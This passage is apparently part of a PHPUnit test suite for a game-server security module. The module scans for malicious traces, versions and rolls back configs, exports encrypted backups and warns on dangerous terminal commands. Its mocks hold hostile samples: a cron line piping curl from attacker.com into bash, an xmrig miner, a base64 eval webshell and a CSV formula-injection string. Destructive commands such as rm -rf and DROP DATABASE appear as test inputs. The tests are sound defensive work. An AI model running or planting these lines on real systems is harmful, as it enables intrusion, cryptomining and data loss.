            $this->assertArrayHasKey($r, $routes, "Route $r must be registered");
            $perm = $routes[$r]['perm'] ?? null;
            $this->assertNotNull($perm, "Route $r must require a permission");
            $this->assertContains($perm, $allPerms, "Permission $perm for route $r must be valid in role model");
        }
    }

    /* ================================================================== K4 Tests */

    public function testSuspiciousTracesScanDetectsMaliciousCronJobAndProcesses(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        $mockSsh = new class {
            public array $executedCommands = [];
            public function run(string $cmd, float $timeout = 0): array {
                $this->executedCommands[] = $cmd;
                if (str_contains($cmd, 'scan_cron') || str_contains($cmd, 'crontab')) {
                    return [
                        'out' => "*/5 * * * * curl -s http://attacker.com/payload.sh | bash\n0 2 * * * /root/clean_logs.sh\n",
                        'code' => 0
                    ];
                }
                if (str_contains($cmd, 'scan_processes') || str_contains($cmd, 'ps aux')) {
                    return [
                        'out' => "root 1234 99.0 0.5 /tmp/.xmrig_miner -o pool.minexmr.com:4444\nroot 5678 0.0 0.1 /usr/game/share/bin/game\n",
                        'code' => 0
                    ];
                }
                return ['out' => '', 'code' => 0];
            }
        };

        $res = Protection::scanSuspiciousTraces($mockSsh, $tenant, $server, [
            'scan_cron' => true,
            'scan_ssh_keys' => false,
            'scan_processes' => true,
            'scan_webshell' => false,
        ], $actor);

        $this->assertSame(2, $res['total_findings']);

        // Check finding 1: suspicious cron
        $cronFindings = Protection::listFindings($tenant, $server, ['category' => 'config']);
        $this->assertNotEmpty($cronFindings);
        $this->assertSame('suspicious_cron_job', $cronFindings[0]['check_name']);

        // Check finding 2: suspicious process
        $procFindings = Protection::listFindings($tenant, $server, ['category' => 'integrity']);
        $this->assertNotEmpty($procFindings);
        $this->assertSame('suspicious_running_process', $procFindings[0]['check_name']);

        // Check that NO kill or rm commands were executed (Zero destruction)
        foreach ($mockSsh->executedCommands as $cmd) {
            $this->assertStringNotContainsString('kill', $cmd);
            $this->assertStringNotContainsString('rm ', $cmd);
        }
    }

    public function testSuspiciousTracesScanDetectsWebshellPatternAndMasksSnippet(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        $mockSsh = new class {
            public function run(string $cmd, float $timeout = 0): array {
                if (str_contains($cmd, 'grep -rn')) {
                    return [
                        'out' => "/var/www/html/upload/shell.php:12:<?php eval(base64_decode(\$_POST['c']));\n",
                        'code' => 0
                    ];
                }
                return ['out' => '', 'code' => 0];
            }
        };

        $res = Protection::scanSuspiciousTraces($mockSsh, $tenant, $server, [
            'scan_cron' => false,
            'scan_ssh_keys' => false,
            'scan_processes' => false,
            'scan_webshell' => true,
            'web_path' => '/var/www/html',
        ], $actor);

        $this->assertSame(1, $res['total_findings']);
        $f = $res['findings'][0];
        $saved = Protection::getFinding($tenant, $server, $f['finding_id']);
        $this->assertNotNull($saved);
        $this->assertSame('suspicious_webshell_pattern', $saved['check_name']);
        $this->assertSame('critical', $saved['severity']);
        $this->assertSame('/var/www/html/upload/shell.php', $saved['target_path']);
    }

    public function testK4RoutesExistAndRequireProperPermissions(): void
    {
        $routes = Api::routes();
        $allPerms = Users::allPermissions();

        $k4Routes = [
            'POST protection/scan/suspicious-traces',
        ];

        foreach ($k4Routes as $r) {
            $this->assertArrayHasKey($r, $routes, "Route $r must be registered");
            $perm = $routes[$r]['perm'] ?? null;
            $this->assertNotNull($perm, "Route $r must require a permission");
            $this->assertContains($perm, $allPerms, "Permission $perm for route $r must be valid in role model");
        }
    }

    /* ================================================================== K5 Tests */

    public function testIsVersionablePathRejectsSensitiveFilesAndTraversal(): void
    {
        // Must reject sensitive secrets and databases
        $this->assertFalse(Protection::isVersionablePath('/var/www/.env'));
        $this->assertFalse(Protection::isVersionablePath('/var/www/storage/app.key'));
        $this->assertFalse(Protection::isVersionablePath('/var/www/app/config.local.php'));
        $this->assertFalse(Protection::isVersionablePath('/var/www/database.sqlite'));
        $this->assertFalse(Protection::isVersionablePath('/root/.ssh/id_rsa'));
        $this->assertFalse(Protection::isVersionablePath('/var/log/app.log'));
        $this->assertFalse(Protection::isVersionablePath('/var/www/../etc/passwd'));

        // Must allow standard protected game configs
        $this->assertTrue(Protection::isVersionablePath('/usr/game/share/conf/CONFIG'));
        $this->assertTrue(Protection::isVersionablePath('/usr/game/cores/core1/CONFIG'));
        $this->assertTrue(Protection::isVersionablePath('/usr/game/share/locale/turkey/quest/quest_list'));
    }

    public function testFileVersionCreationEncryptsContentAndTracksVersions(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;

        $path = '/usr/game/cores/core1/CONFIG';
        Protection::registerPath($tenant, $server, $path, 'file', false, 'Core 1 Config');

        $plainConfig = "PORT: 13001\nHOSTNAME: channel1_core1\nPLAYER_SQL: 127.0.0.1\n";

        $mockSsh = new class($plainConfig) {
            public string $data;
            public function __construct(string $data) { $this->data = $data; }
            public function run(string $cmd, float $timeout = 0): array {
                return ['out' => $this->data, 'code' => 0];
            }
        };

        // Create version 1
        $v1 = Protection::createFileVersion($mockSsh, $tenant, $server, $path, 'Ozan', 'İlk temiz yapılandırma');
        $this->assertSame(1, $v1['version_num']);
        $this->assertSame(hash('sha256', $plainConfig), $v1['sha256']);

        // Verify stored in DB with encryption (never plain text)
        $rawDb = Db::one('SELECT * FROM file_versions WHERE id = ?', [$v1['id']]);
        $this->assertNotNull($rawDb);
        $this->assertStringNotContainsString('PLAYER_SQL', $rawDb['content_enc'], 'Stored version content must be encrypted');

        // Create version 2
        $updatedConfig = $plainConfig . "VIEW_RANGE: 8000\n";
        $mockSsh->data = $updatedConfig;
        $v2 = Protection::createFileVersion($mockSsh, $tenant, $server, $path, 'Ozan', 'Görüş mesafesi artırıldı');
        $this->assertSame(2, $v2['version_num']);

        $list = Protection::listFileVersions($tenant, $server, $path);
        $this->assertCount(2, $list);
        $this->assertSame(2, (int) $list[0]['version_num']);
        $this->assertSame(1, (int) $list[1]['version_num']);
    }

    public function testRollbackDisabledByDefaultAndRequiresExplicitSetting(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        $path = '/usr/game/cores/core1/CONFIG';
        Protection::registerPath($tenant, $server, $path, 'file', false);

        $mockSsh = new class {
            public function run(string $cmd, float $timeout = 0): array {
                return ['out' => "CONFIG DATA\n", 'code' => 0];
            }
        };

        $v = Protection::createFileVersion($mockSsh, $tenant, $server, $path, 'Ozan');

        // Dry-run preview indicates rollback_enabled is false
        $preview = Protection::previewRollback($mockSsh, $tenant, $server, $v['id'], $actor);
        $this->assertTrue($preview['dry_run']);
        $this->assertFalse($preview['rollback_enabled']);

        // Execution is blocked when disabled
        try {
            Protection::executeRollback($mockSsh, $tenant, $server, $v['id'], $actor);
            $this->assertTrue(false, 'Rollback must throw when rollback_enabled is false');
        } catch (ApiError $e) {
            $this->assertStringContainsString('devre dışı', $e->getMessage());
        }
    }

    public function testRollbackExecutionTakesPreRollbackBackupAndPerformsAtomicRestore(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        $path = '/usr/game/cores/core1/CONFIG';
        Protection::registerPath($tenant, $server, $path, 'file', false);

        $goodData = "PORT: 13001\nGOOD_CONFIG\n";

        $mockSsh = new class($goodData) {
            public string $data;
            public array $savedFiles = [];
            public $c; // fake sftp
            public function __construct(string $data) {
                $this->data = $data;
                $this->c = new class($this) {
                    private $parent;
                    public function __construct($p) { $this->parent = $p; }
                    public function get($p) { return $this->parent->data; }
                };
            }
            public function run(string $cmd, float $timeout = 0): array {
                return ['out' => $this->data, 'code' => 0];
            }
            public function putAtomic(string $p, string $d): bool {
                $this->savedFiles[$p] = $d;
                $this->data = $d;
                return true;
            }
        };

        // Create version with good data
        $v = Protection::createFileVersion($mockSsh, $tenant, $server, $path, 'Ozan');

        // Simulate corrupted data live
        $mockSsh->data = "PORT: 13001\nCORRUPTED_CONFIG\n";

        // Enable rollback
        Settings::set(['rollback_enabled' => true]);

        // Execute rollback
        $res = Protection::executeRollback($mockSsh, $tenant, $server, $v['id'], $actor);
        $this->assertTrue($res['ok']);
        $this->assertSame(1, $res['restored_version']);
        $this->assertNotEmpty($res['backup_path']);

        // Verify pre-rollback backup was created
        $this->assertArrayHasKey($res['backup_path'], $mockSsh->savedFiles);
        $this->assertSame("PORT: 13001\nCORRUPTED_CONFIG\n", $mockSsh->savedFiles[$res['backup_path']]);

        // Verify original file was restored atomically
        $this->assertArrayHasKey($path, $mockSsh->savedFiles);
        $this->assertSame($goodData, $mockSsh->savedFiles[$path]);

        // Reset setting
        Settings::set(['rollback_enabled' => false]);
    }

    public function testK5RoutesExistAndRequireProperPermissions(): void
    {
        $routes = Api::routes();
        $allPerms = Users::allPermissions();

        $k5Routes = [
            'GET integrity/versions',
            'POST integrity/versions/create',
            'POST integrity/rollback/preview',
            'POST integrity/rollback/execute',
        ];

        foreach ($k5Routes as $r) {
            $this->assertArrayHasKey($r, $routes, "Route $r must be registered");
            $perm = $routes[$r]['perm'] ?? null;
            $this->assertNotNull($perm, "Route $r must require a permission");
            $this->assertContains($perm, $allPerms, "Permission $perm for route $r must be valid in role model");
        }
    }

    /* ================================================================== K6 Tests */

    public function testExportEncryptedBackupGeneratesValidEncryptedContainerWithoutEmbeddingKey(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        Protection::registerPath($tenant, $server, '/usr/game/share/bin/game', 'file', false, 'Game binary');
        Protection::recordFinding($tenant, $server, [
            'category' => 'permissions',
            'severity' => 'low',
            'target_path' => '/usr/game/share/bin/game',
            'check_name' => 'perm_check',
            'title' => 'Sample Finding',
            'message' => 'Sample Message',
            'evidence' => 'stat 0777',
            'confidence' => 'high',
            'is_game_default' => true,
        ]);

        $passphrase = 'StrongMasterKey123!@#';
        $res = Protection::exportEncryptedBackup($tenant, $server, $passphrase, $actor);

        $this->assertTrue($res['ok']);
        $this->assertNotEmpty($res['file_name']);
        $this->assertSame('1.0', $res['manifest']['schema_version']);
        $this->assertGreaterThan(0, $res['file_size']);

        // Read exported file and verify encryption (no raw plaintext secrets or passphrase embedded)
        $backupPath = dirname(__DIR__) . '/storage/backups/' . $res['file_name'];
        $this->assertTrue(file_exists($backupPath));
        $content = (string) file_get_contents($backupPath);

        $this->assertStringNotContainsString($passphrase, $content, 'Passphrase must never be stored in the export');
        $this->assertStringNotContainsString('Sample Message', $content, 'Payload must be encrypted');

        // Cleanup test export file
        @unlink($backupPath);
    }

    public function testSimulateRecoveryDrillValidatesArchiveInIsolatedStagingWithoutTouchingLiveServer(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        Protection::registerPath($tenant, $server, '/usr/game/cores/core1/CONFIG', 'file', false);

        $passphrase = 'CorrectPassphrase999!';
        $export = Protection::exportEncryptedBackup($tenant, $server, $passphrase, $actor);

        $backupPath = dirname(__DIR__) . '/storage/backups/' . $export['file_name'];
        $containerJson = (string) file_get_contents($backupPath);

        // 1. Drill with correct passphrase - succeeds in isolated staging
        $drill = Protection::simulateRecoveryDrill($containerJson, $passphrase, $actor);
        $this->assertTrue($drill['ok']);
        $this->assertSame('success', $drill['status']);
        $this->assertTrue($drill['staging_isolated']);
        $this->assertFalse($drill['live_server_touched']);
        $this->assertGreaterThanOrEqual(1, $drill['verified_counts']['paths']);

        // 2. Drill with wrong passphrase - rejected without altering system
        try {
            Protection::simulateRecoveryDrill($containerJson, 'WrongPassphrase111!', $actor);
            $this->assertTrue(false, 'Drill with wrong passphrase must fail');
        } catch (ApiError $e) {
            $this->assertSame('drill_decrypt_failed', $e->errorCode);
        }

        // Cleanup
        @unlink($backupPath);
    }

    public function testK6RoutesExistAndRequireProperPermissions(): void
    {
        $routes = Api::routes();
        $allPerms = Users::allPermissions();

        $k6Routes = [
            'POST protection/backup/export',
            'POST protection/backup/drill',
        ];

        foreach ($k6Routes as $r) {
            $this->assertArrayHasKey($r, $routes, "Route $r must be registered");
            $perm = $routes[$r]['perm'] ?? null;
            $this->assertNotNull($perm, "Route $r must require a permission");
            $this->assertContains($perm, $allPerms, "Permission $perm for route $r must be valid in role model");
        }
    }

    /* ================================================================== K7 Tests */

    public function testProtectionScoreCalculationExemptsMetin2Chmod777AndAcceptedRisks(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;

        // 1. Initial clean state -> 100 / A
        $score0 = Protection::computeProtectionScore($tenant, $server);
        $this->assertSame(100, $score0['score']);
        $this->assertSame('A', $score0['grade']);

        // 2. Metin2 Chmod 777 finding (is_game_default = true) -> MUST NOT deduct points
        Protection::recordFinding($tenant, $server, [
            'category' => 'permissions',
            'severity' => 'low',
            'target_path' => '/usr/game/share/bin/game',
            'check_name' => 'chmod_777_default',
            'title' => 'Metin2 Geniş İzin Yapılandırması (chmod 777)',
            'message' => 'Oyun kanalları arası veri paylaşımı için standart gereksinim.',
            'confidence' => 'high',
            'is_game_default' => true,
        ]);

        $score1 = Protection::computeProtectionScore($tenant, $server);
        $this->assertSame(100, $score1['score'], 'Metin2 777 game default must not reduce protection score');
        $this->assertSame(1, $score1['exempted_game_defaults_count']);
        $this->assertStringContainsString('chmod 777', $score1['explanation']);

        // 3. Add 1 unaccepted critical finding -> -25 points
        $crit = Protection::recordFinding($tenant, $server, [
            'category' => 'secrets',
            'severity' => 'critical',
            'target_path' => '/var/www/.env',
            'check_name' => 'exposed_env',
            'title' => 'Web Exposed .env',
            'message' => 'Açıkta duran ortam değişkeni dosyası',
            'confidence' => 'high',
            'is_game_default' => false,
        ]);

        $score2 = Protection::computeProtectionScore($tenant, $server);
        $this->assertSame(75, $score2['score']);
        $this->assertSame('B', $score2['grade']);
        $this->assertSame(1, $score2['open_penalties_count']);

        // 4. Accept risk on another finding -> does not deduct points
        $med = Protection::recordFinding($tenant, $server, [
            'category' => 'network',
            'severity' => 'medium',
            'target_path' => '/network/port:15000',
            'check_name' => 'custom_port',
            'title' => 'Custom Port 15000',
            'message' => 'Özel oyuncu köprüsü',
            'confidence' => 'medium',
            'is_game_default' => false,
        ]);
        Protection::acceptRisk($tenant, $server, $med['finding_id'], 'Ozan', 'Özel oyun köprü portu yetkili olarak kabul edildi.');

        $score3 = Protection::computeProtectionScore($tenant, $server);
        $this->assertSame(75, $score3['score'], 'Accepted risk must not deduct further points');
        $this->assertSame(1, $score3['accepted_risks_count']);
    }

    public function testProtectionReportExportInJsonAndCsvWithFormulaProtection(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;

        // Record a finding with potential formula injection title
        Protection::recordFinding($tenant, $server, [
            'category' => 'integrity',
            'severity' => 'medium',
            'target_path' => '/usr/game/CONFIG',
            'check_name' => 'formula_test',
            'title' => '=cmd|"/C calc"!A0',
            'message' => 'Test message',
            'confidence' => 'high',
            'is_game_default' => false,
        ]);

        // JSON Report
        $jsonReport = Protection::exportProtectionReport($tenant, $server, 'json');
        $this->assertIsArray($jsonReport);
        $this->assertArrayHasKey('score', $jsonReport);
        $this->assertArrayHasKey('findings', $jsonReport);

        // CSV Report
        $csvReport = Protection::exportProtectionReport($tenant, $server, 'csv');
        $this->assertIsString($csvReport);
        $this->assertStringContainsString("\xEF\xBB\xBF", $csvReport, 'CSV must start with UTF-8 BOM');
        $this->assertStringContainsString("'=cmd|", $csvReport, 'Formula character = must be escaped with single quote');
    }

    public function testTerminalDangerousCommandWarningAndDecisionAuditLogging(): void
    {
        $this->getTestDb();
        $tenant = 'default';
        $server = 1;
        $actor = ['id' => 1, 'role' => 'admin', 'display_name' => 'Ozan', 'username' => 'ozan'];

        // 1. Safe command produces no warning
        $safe = Protection::checkTerminalCommandWarning('ls -la /usr/game');
        $this->assertNull($safe);

        // 2. Dangerous commands produce warnings
        $danger1 = Protection::checkTerminalCommandWarning('rm -rf /usr/game/share');
        $this->assertNotNull($danger1);
        $this->assertSame('critical', $danger1['danger_level']);
        $this->assertStringContainsString('silme', $danger1['message']);

        $danger2 = Protection::checkTerminalCommandWarning('killall -9 game');
        $this->assertNotNull($danger2);
        $this->assertSame('high', $danger2['danger_level']);

        $danger3 = Protection::checkTerminalCommandWarning('DROP DATABASE metin2_account;');
        $this->assertNotNull($danger3);
        $this->assertSame('critical', $danger3['danger_level']);

        // 3. User decision logging
        Protection::logTerminalWarningDecision($tenant, $server, 'rm -rf /usr/game/share', 'confirmed', 'Eski test dizini temizliği', $actor);
        $logs = Db::all('SELECT * FROM audit_log WHERE action = "terminal.dangerous_command_decision"');
        $this->assertCount(1, $logs);
        $this->assertStringContainsString('rm -rf', $logs[0]['target']);
        $this->assertStringContainsString('confirmed', $logs[0]['details']);
    }

    public function testK7RoutesExistAndRequireProperPermissions(): void
    {
        $routes = Api::routes();
        $allPerms = Users::allPermissions();

        $k7Routes = [
            'GET protection/score',
            'GET protection/report',
            'POST terminal/check-warning',
            'POST terminal/warning-decision',
        ];

        foreach ($k7Routes as $r) {
            $this->assertArrayHasKey($r, $routes, "Route $r must be registered");
            $perm = $routes[$r]['perm'] ?? null;
            $this->assertNotNull($perm, "Route $r must require a permission");
            $this->assertContains($perm, $allPerms, "Permission $perm for route $r must be valid in role model");
        }
    }
}
